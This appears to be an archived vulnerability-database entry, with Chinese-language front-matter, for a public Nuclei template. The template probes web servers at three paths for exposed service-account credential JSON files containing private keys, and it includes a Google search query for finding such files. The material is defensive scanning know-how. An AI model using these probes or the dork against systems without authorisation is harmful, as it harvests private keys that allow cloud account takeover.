---
title: 'service-account-credentials: Service Account Credentials File Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Service Account Credentials
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/service-account-credentials.yaml
biupoc_url: https://poc.biu.life/ti/oujk32Eib_NOdwF7qoBmUup0wvp4HczMVLhwI_YlVK8Bkw-2DmQLFL15fa4xIWQ1iDxjrSPwYwjsA4olq2hCgYSTAP0nSG9ADMnEuaEmaw
references:
- https://www.scribd.com/document/750003702/nykaa
- https://docs.cloud.google.com/iam/docs/service-account-creds
- https://docs.cloud.google.com/iam/docs/best-practices-for-managing-service-account-keys
- https://cloud.google.com/blog/products/identity-security/automatically-disabling-leaked-service-account-keys-what-you-need-to-know
- https://docs.cloud.google.com/security-command-center/docs/findings/threats/account-has-leaked-credentials
- https://vettrivel007.medium.com/exposed-private-key-leads-to-google-cloud-service-account-takeover-privilege-escalation-6f031e20c819
- https://www.obsidiansecurity.com/blog/service-account-security-best-practices
- https://www.beyondtrust.com/blog/entry/how-to-manage-and-secure-service-accounts-best-practices
- https://www.syteca.com/en/blog/service-account-security
- https://reliaquest.com/blog/service-account-abuse/
---

# service-account-credentials: Service Account Credentials File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oujk32Eib_NOdwF7qoBmUup0wvp4HczMVLhwI_YlVK8Bkw-2DmQLFL15fa4xIWQ1iDxjrSPwYwjsA4olq2hCgYSTAP0nSG9ADMnEuaEmaw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Service Account Credentials
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Service Account Credentials internal file is exposed.

## PoC

```yaml
id: service-account-credentials

info:
  name: Service Account Credentials File Disclosure
  author: ritikchaddha
  severity: medium
  description: Service Account Credentials internal file is exposed.
  reference:
    - https://x.com/KHIZER_JAVED47/status/1864473060109381690
  metadata:
    verified: true
    max-request: 2
    google-query: intitle:"index of" "service-Account-Credentials.json"
  tags: privatekey,exposure,files,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/assets/other/service-account-credentials.json"
      - "{{BaseURL}}/service-account-credentials.json"
      - "{{BaseURL}}/serviceAccountCredentials.json"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"private_key_id":'
          - '"private_key":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022022128afcc49dd499252604d404fc5bd80258a9b109eac71f2e0c66fc630288a50221009662e7e10aa3f5ddda29cac0aafe80829048dc2e89eed0636191ef02721aac8e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_service-account-credentials-service-account-credentials-file-disclosure.yaml`](../../pocs/2025/2025_service-account-credentials-service-account-credentials-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/service-account-credentials.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://docs.cloud.google.com/iam/docs/service-account-creds
- https://docs.cloud.google.com/iam/docs/best-practices-for-managing-service-account-keys
- https://cloud.google.com/blog/products/identity-security/automatically-disabling-leaked-service-account-keys-what-you-need-to-know
- https://docs.cloud.google.com/security-command-center/docs/findings/threats/account-has-leaked-credentials
- https://vettrivel007.medium.com/exposed-private-key-leads-to-google-cloud-service-account-takeover-privilege-escalation-6f031e20c819
- https://www.obsidiansecurity.com/blog/service-account-security-best-practices
- https://www.beyondtrust.com/blog/entry/how-to-manage-and-secure-service-accounts-best-practices
- https://www.syteca.com/en/blog/service-account-security
- https://reliaquest.com/blog/service-account-abuse/
